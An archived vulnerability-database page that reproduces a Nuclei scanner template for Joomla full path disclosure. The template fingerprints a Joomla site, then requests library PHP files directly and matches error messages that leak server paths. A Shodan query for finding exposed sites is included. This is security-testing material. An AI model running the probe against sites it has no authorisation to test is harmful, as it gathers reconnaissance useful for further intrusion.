---
title: 'joomla-fpd: Joomla! - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: joomla
product: joomla
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/joomla-fpd.yaml
biupoc_url: https://poc.biu.life/ti/LQ_Ti4G0C9dC4-XmO9G8ecm-XP6XVLX2GlSPBpIOzJ9a0xy_Q5eGlfM2lCiaZJ0CXliM2IkTmQS5H-dobZM
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/joomla-fpd.yaml
- https://developer.joomla.org/component/content/article/796-20191201-core-path-disclosure-in-framework-files.html
- https://www.cybersecurity-help.cz/vdb/SB2022083018
- https://www.exploit-db.com/exploits/51334
- https://developer.joomla.org/security-centre/884-20220801-core-multiple-full-path-disclosures-because-of-missing-jexec-or-die-check.html
- https://nvd.nist.gov/vuln/detail/CVE-2017-8057
- https://www.clouddefense.ai/cve/2017/CVE-2017-8057
- https://s4e.io/tools/joomla-full-path-disclosure-scanner
- https://owasp.org/www-community/attacks/Full_Path_Disclosure
- https://github.com/afine-com/CVE-2024-5735
---

# joomla-fpd: Joomla! - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LQ_Ti4G0C9dC4-XmO9G8ecm-XP6XVLX2GlSPBpIOzJ9a0xy_Q5eGlfM2lCiaZJ0CXliM2IkTmQS5H-dobZM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：joomla
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Detects full path disclosure in Joomla! sending requests to specific paths and identifying fatal error stack traces that leaked absolute filesystem paths.

## PoC

```yaml
id: joomla-fpd

info:
  name: Joomla! - Full Path Disclosure
  author: pussycat0x
  severity: low
  description: |
    Detects full path disclosure in Joomla! sending requests to specific paths and identifying fatal error stack traces that leaked absolute filesystem paths.
  reference:
    - https://developer.joomla.org/security-centre/884-20220801-core-multiple-full-path-disclosures-because-of-missing-jexec-or-die-check.html
  metadata:
    verified: true
    shodan-query: http.component:"joomla"
  tags: joomla,misconfiguration,fpd,disclosure,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}/administrator/manifests/files/joomla.xml" # >= 1.6.0
      - "{{BaseURL}}/language/en-GB/en-GB.xml" # >= 1.5.0 and <= 1.5.26
      - "{{BaseURL}}/README.txt"
      - "{{BaseURL}}/modules/custom.xml" # < 1.5.0
      - "{{BaseURL}}" # >= 1.5.0 and <= 1.5.26

    stop-at-first-match: true
    host-redirects: true
    max-redirects: 2

    matchers-condition: or
    matchers:
      - type: word
        part: body
        words:
          - "<version>"
          - "<creationDate>"
          - "</metafile>"
        condition: and
        internal: true

      - type: regex
        part: body
        regex:
          - "(?:<div[^>]+id=\"wrapper_r\"|<(?:link|script)[^>]+(?:feed|components)/com_|<table[^>]+class=\"pill)"
          - "(?i)<meta\\s+name=[\"']generator[\"']\\s+content=[\"']\\s*joomla[^\"']*"
          - "(?i)Joomla_([\\d.|\\d]+)_version_history"
          - "FILES_JOOMLA_XML_DESCRIPTION"
        condition: or
        internal: true

  - method: GET
    path:
      - "{{BaseURL}}/libraries/phputf8/utils/bad.php"
      - "{{BaseURL}}/libraries/php-inputfilter/inputfilter.php"
      - "{{BaseURL}}/libraries/php-fileupload/fileupload.php"
      - "{{BaseURL}}/libraries/joomla/filesystem/archive/archive.php"
      - "{{BaseURL}}/libraries/joomla/filesystem/archive/tar.php"
      - "{{BaseURL}}/libraries/joomla/filesystem/archive/zip.php"
      - "{{BaseURL}}/libraries/phpmailer/phpmailer.php"
      - "{{BaseURL}}/libraries/phputf8/utils/unicode.php"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "(?i)in\\s+/.*\\.php\\s+on\\s+line\\s+\\d+"
          - "(?i)fatal\\s+error"
          - "(?i)warning"
          - "(?i)notice"
        condition: or

      - type: status
        status:
          - 200

      - type: regex
        part: body
        regex:
          - "(/[^\\s:]+/joomla[^\\s:]*)"
          - "(/[^\\s:]+/libraries[^\\s:]*)"
# digest: 4a0a0047304502210093a9f1dca2b4502bdec09a9bd6e2483d4caddc3e67de61cc140a53bf67cea910022068e91f07d117324b1c71c0ca6f4cd623abe03f294576892fd5f11f1f070ddf4b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_joomla-fpd-joomla-full-path-disclosure.yaml`](../../pocs/2026/2026_joomla-fpd-joomla-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/joomla-fpd.yaml
- https://developer.joomla.org/component/content/article/796-20191201-core-path-disclosure-in-framework-files.html
- https://www.cybersecurity-help.cz/vdb/SB2022083018
- https://www.exploit-db.com/exploits/51334
- https://developer.joomla.org/security-centre/884-20220801-core-multiple-full-path-disclosures-because-of-missing-jexec-or-die-check.html
- https://nvd.nist.gov/vuln/detail/CVE-2017-8057
- https://www.clouddefense.ai/cve/2017/CVE-2017-8057
- https://s4e.io/tools/joomla-full-path-disclosure-scanner
- https://owasp.org/www-community/attacks/Full_Path_Disclosure
- https://github.com/afine-com/CVE-2024-5735
